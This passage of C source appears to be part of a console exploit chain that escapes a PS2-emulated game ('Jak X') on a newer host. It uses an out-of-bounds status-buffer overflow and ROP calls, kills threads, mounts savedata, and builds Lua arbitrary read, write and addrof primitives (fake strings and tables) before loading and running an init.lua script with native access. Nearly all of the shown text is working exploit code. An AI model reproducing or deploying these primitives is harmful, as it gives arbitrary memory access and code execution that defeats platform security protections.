    write64(L + L_TOP_OFFSET, top + 0x10);
}

/* setup_lua_primitives: FAKE_STRING (arbitrary read), ADDROF_TABLE/WRITE_TABLE (addrof/write),
   call_rop_internal (cclosure on LUA_PIVOT1), + exports constants as lua globals for init.lua.
   (the original's send_notification/fios_base/user_id omitted: not needed/not available.) */
static void setup_lua_primitives(u64 L)
{
    u64 fake_string_addr = create_fake_string();
    u64 string_data_base = fake_string_addr + 0x20;
    lua_push_tvalue(L, fake_string_addr, LUA_TLNGSTR_GC);
    call_rop(LUA_SETGLOBAL, 0, L, PS2_TO_NATIVE((u32)(u64) "FAKE_STRING"));

    u64 addrof_table = call_rop(LUA_NEWTABLE, 0, L);
    if (addrof_table == 0)
    {
        return;
    }
    u64 array_addr = fake_table_offset;
    for (u64 i = 0; i < 8; i++)
    {
        write64(array_addr + i * 16 + 0x00, 0);
        write32(array_addr + i * 16 + 0x08, LUA_TNIL);
        write32(array_addr + i * 16 + 0x0C, 0);
    }
    write32(addrof_table + 0x0C, 8);          /* sizearray */
    write64(addrof_table + 0x10, array_addr); /* array -> fake_table */
    lua_push_tvalue(L, addrof_table, LUA_TTABLE);
    call_rop(LUA_SETGLOBAL, 0, L, PS2_TO_NATIVE((u32)(u64) "ADDROF_TABLE"));

    u64 write_table = call_rop(LUA_NEWTABLE, 0, L);
    if (write_table == 0)
    {
        return;
    }
    write32(write_table + 0x0C, 8);
    write64(write_table + 0x10, addrof_table); /* array -> ADDROF_TABLE struct */
    lua_push_tvalue(L, write_table, LUA_TTABLE);
    call_rop(LUA_SETGLOBAL, 0, L, PS2_TO_NATIVE((u32)(u64) "WRITE_TABLE"));

    lua_pushcclosure(L, LUA_PIVOT1);
    call_rop(LUA_SETGLOBAL, 0, L, PS2_TO_NATIVE((u32)(u64) "call_rop_internal"));

    lua_push_integer(L, array_addr);
    call_rop(LUA_SETGLOBAL, 0, L, PS2_TO_NATIVE((u32)(u64) "ARRAY_ADDR"));
    lua_push_integer(L, string_data_base);
    call_rop(LUA_SETGLOBAL, 0, L, PS2_TO_NATIVE((u32)(u64) "STRING_BASE"));
    lua_push_integer(L, eboot_base);
    call_rop(LUA_SETGLOBAL, 0, L, PS2_TO_NATIVE((u32)(u64) "EBOOT_BASE"));
    lua_push_integer(L, libc_base);
    call_rop(LUA_SETGLOBAL, 0, L, PS2_TO_NATIVE((u32)(u64) "LIBC_BASE"));
    lua_push_integer(L, fios_base);
    call_rop(LUA_SETGLOBAL, 0, L, PS2_TO_NATIVE((u32)(u64) "FIOS_BASE"));
    lua_push_integer(L, L);
    call_rop(LUA_SETGLOBAL, 0, L, PS2_TO_NATIVE((u32)(u64) "LUA_STATE"));
    lua_push_integer(L, (u64)(u32)user_id);
    call_rop(LUA_SETGLOBAL, 0, L, PS2_TO_NATIVE((u32)(u64) "USER_ID"));
}

static void show_dialog(const char *message); /* fwd decl: defined before main, used here for the error log */
static void initialize_lua(void)
{
    u32 P0 = 0x00330100u, P1 = 0x00330140u, P2 = 0x00330180u;
    wstr(P0, "/savedata0/lua/init.lua");
    wstr(P1, "/savedata1/lua/init.lua");
    wstr(P2, "/savedata2/lua/init.lua");
    /* getuid + mount now in main (get_userid + mount_savedata_readonly). Here just the lua. */
    u64 L = call_rop(LUA_NEWSTATE, 0, LUA_ALLOCATOR, 0);
    if (L == 0)
    {
        send_notification("Jak X: lua_State FAILED (newstate=0)");
        return;
    }
    send_notification("Jak X: lua_State created");

    /* === luac0re FLOW via CLEAN-RETURN: requiref x10 + setup_lua_primitives + loadfile + pcall === */
    u64 liboff[10] = {LUALIB_G, LUALIB_PACKAGE, LUALIB_COROUTINE, LUALIB_TABLE, LUALIB_IO,
                      LUALIB_OS, LUALIB_STRING, LUALIB_MATH, LUALIB_UTF8, LUALIB_DEBUG};
    static const char *const libnm[10] = {"_G", "package", "coroutine", "table", "io",
                                          "os", "string", "math", "utf8", "debug"};
    for (int j = 0; j < 10; j++)
    {
        /* name via string LITERAL (in .rodata, copied by the decoder to 0x800xxx) — NOT wstr at 0x336000 */
        call_rop(LUA_REQUIREF, 0, L, PS2_TO_NATIVE((u32)(u64)libnm[j]), liboff[j], 1);
        write64(L + 0x10, read64(L + 0x10) - 0x10); /* pop */
    }
    send_notification("Jak X: stdlib loaded (requiref x10)");

    setup_lua_primitives(L); /* FAKE_STRING/ADDROF_TABLE/WRITE_TABLE/call_rop_internal + global constants */

    u64 paths[3] = {PS2_TO_NATIVE(P0), PS2_TO_NATIVE(P1), PS2_TO_NATIVE(P2)};
    int good = -1;
    for (int p = 0; p < 3; p++)
    {
        u64 lr = call_rop(LUA_LOADFILE, 0, L, paths[p], 0);
        if (lr == 0)
        {
            good = p;
            break;
        }
    }
    if (good < 0)
    {
        send_notification("Jak X: loadfile init.lua FAILED");
        return;
    } /* loadfile failed -> return (no pcall on a nonexistent chunk), like luac0re */

    send_notification("Jak X: init.lua found, running pcall");
    u64 ex = call_rop(LUA_PCALL, 0, L, 0, 0, 0);
    if (ex == 0)
    {
        send_notification("Jak X: init.lua EXECUTED!");
        return;
    }
    /* pcall error: luac0re check + reading the lua log (LUA_ERRRUN) + show_dialog */
    if (ex == 2) /* LUA_ERRRUN */
    {
        send_notification("Jak X: LUA_ERRRUN (runtime error)");
        static char log_path[] = "/av_contents/content_tmp/lua_log.txt";
        char log_buffer[8192];
        u64 fd = call_rop(sceKernelOpen, 0, PS2_TO_NATIVE((u32)log_path), 0x0000, 0);
        if ((s64)fd >= 0)
        {
            u64 n = call_rop(sceKernelRead, 0, fd, PS2_TO_NATIVE((u32)log_buffer), sizeof(log_buffer) - 1);
            call_rop(sceKernelClose, 0, fd);
            if ((s64)n > 0)
            {
                log_buffer[n] = '\0';
                show_dialog(log_buffer);
            }
            else
                send_notification("Jak X: lua log empty");
        }
        else
            send_notification("Jak X: lua log not openable");
    }
    else if (ex == 4)
        send_notification("Jak X: LUA_ERRMEM (memory)");
    else if (ex == 5)
        send_notification("Jak X: LUA_ERRERR (error handler)");
    else
        send_notification("Jak X: pcall error (unknown code)");
}

/* ===== functions ported from luac0re (they were missing) ===== */
static void write_oob16(u32 offset, u16 value)
{
    write_oob8(offset + 0, (u8)(value >> 0));
    write_oob8(offset + 1, (u8)(value >> 8));
}
static void write_oob32(u32 offset, u32 value)
{
    write_oob8(offset + 0, (u8)(value >> 0));
    write_oob8(offset + 1, (u8)(value >> 8));
    write_oob8(offset + 2, (u8)(value >> 16));
    write_oob8(offset + 3, (u8)(value >> 24));
}
/* s_status_buffer_overflow standalone (like luac0re); our set_oob_index already inlines it */
static void s_status_buffer_overflow(u8 *overflow, u32 size) __attribute__((unused));
static void s_status_buffer_overflow(u8 *overflow, u32 size)
{
    reset_s_status_index();
    for (int i = 0; i < 0x10; i++)
        *(volatile u8 *)SCMD_SEND = 0;
    for (u32 i = 0; i < size; i++)
        *(volatile u8 *)SCMD_SEND = overflow[i];
}
static void u64_to_str(u64 num, char *str) __attribute__((unused));
static void u64_to_str(u64 num, char *str)
{
    int i = 0;
    if (num == 0)
    {
        str[0] = '0';
        str[1] = '\0';
        return;
    }
    while (num > 0)
    {
        u64 quotient = 0, remainder = 0;
        for (int bit = 63; bit >= 0; bit--)
        {
            remainder <<= 1;
            if (num & (1ULL << bit))
                remainder |= 1;
            if (remainder >= 10)
            {
                remainder -= 10;
                quotient |= (1ULL << bit);
            }
        }
        str[i++] = (char)(remainder + '0');
        num = quotient;
    }
    str[i] = '\0';
    int s = 0, e = i - 1;
    while (s < e)
    {
        char t = str[s];
        str[s] = str[e];
        str[e] = t;
        s++;
        e--;
    }
}
static void u64_to_hex(u64 num, char *str) __attribute__((unused));
static void u64_to_hex(u64 num, char *str)
{
    int i = 2;
    str[0] = '0';
    str[1] = 'x';
    if (num == 0)
    {
        str[2] = '0';
        str[3] = '\0';
        return;
    }
    while (num > 0)
    {
        int digit = (int)(num & 0xF);
        str[i++] = (char)((digit < 10) ? (digit + '0') : (digit - 10 + 'A'));
        num >>= 4;
    }
    str[i] = '\0';
    int s = 2, e = i - 1;
    while (s < e)
    {
        char t = str[s];
        str[s] = str[e];
        str[e] = t;
        s++;
        e--;
    }
}
/* show_dialog (like luac0re): dialog via sceMsgDialog* + magic 0xC0D1A109+param; resident native scratch */
#define DIALOG_SCRATCH PS2_TO_NATIVE(0x00336000u)
static void show_dialog(const char *message) __attribute__((unused));
static void show_dialog(const char *message)
{
    call_rop(sceMsgDialogTerminate);
    call_rop(sceMsgDialogInitialize);
    u64 dialog_param_addr = DIALOG_SCRATCH;
    u64 msg_param_addr = DIALOG_SCRATCH + 0x88;
    for (int i = 0; i < 0x88; i++)
        write8(dialog_param_addr + i, 0);
    for (int i = 0; i < 0x20; i++)
        write8(msg_param_addr + i, 0);
    u32 magic = (u32)(0xC0D1A109 + dialog_param_addr);
    write64(dialog_param_addr + 0x00, 0x30);
    write32(dialog_param_addr + 0x2C, magic);
    write64(dialog_param_addr + 0x30, 0x88);
    write32(dialog_param_addr + 0x38, 1);
    write64(dialog_param_addr + 0x40, msg_param_addr);
    write32(dialog_param_addr + 0x58, (u32)user_id);
    write32(msg_param_addr + 0x00, 0);
    write64(msg_param_addr + 0x08, PS2_TO_NATIVE((u32)message));
    u64 msg_ret = call_rop(sceMsgDialogOpen, 0, dialog_param_addr);
    if (msg_ret != 0)
        send_notification("sceMsgDialogOpen failed");
}

/* On-screen notification of the kill_threads result: "KT t=<tid> killed=<N> recheck=<M>".
   killed>0 and recheck=0 -> we killed N real threads and they are dead. */
static void notify_kill_threads(void)
{
    char buf[64], h[20];
    int p = 0;
    const char *s1 = "KT t=";
    for (int i = 0; s1[i]; i++)
        buf[p++] = s1[i];
    u64_to_hex((u64)(u32)g_kt_mytid, h);
    for (int i = 0; h[i]; i++)
        buf[p++] = h[i];
    const char *s2 = " killed=";
    for (int i = 0; s2[i]; i++)
        buf[p++] = s2[i];
    u64_to_hex((u64)(u32)g_kt_killed, h);
    for (int i = 0; h[i]; i++)
        buf[p++] = h[i];
    const char *s3 = " recheck=";
    for (int i = 0; s3[i]; i++)
        buf[p++] = s3[i];
    u64_to_hex((u64)(u32)g_kt_recheck, h);
    for (int i = 0; h[i]; i++)
        buf[p++] = h[i];
    buf[p] = 0;
    send_notification(buf);
}

int main()
{
    detect_region();
    if (get_thread_id && terminate_thread && delete_thread)
    {
        kill_threads();
    }
    init_eboot_offsets();
    if (eboot_base == 0)
    {
        for (;;)
        {
        }
    }
    init_libc_offsets();
    init_r14_check();
    setup_rop();
    init_function_offsets(); /* AFTER setup_rop: clean-return ready -> stable read64, like luac0re */
    init_fios_offsets();
    notify_kill_threads();                      /* kill CONFIRMATION: "KT t=<tid> killed=<N real killed> recheck=<must be 0>" */
    send_notification("Jak X: masticore init"); /* FIRST syscall: if it appears, the context is NOT blocked */
    get_userid();                               /* user_id in main, before initialize_lua (like luac0re) */
    send_notification("Jak X: bootstrap + getuid OK");
    if (mount_savedata_readonly() == -1)
    {
        send_notification("Jak X: MOUNT FAILED");
        return -1;
    } /* mount failed -> abort */
    send_notification("Jak X: savedata mounted");
    initialize_lua(); /* trigger method70 + feed are now done in Lua (door1.lua), not here (the EE guest stalls) */
    return 0;         /* no hang: after pcall init.lua has control (like luac0re) */
}
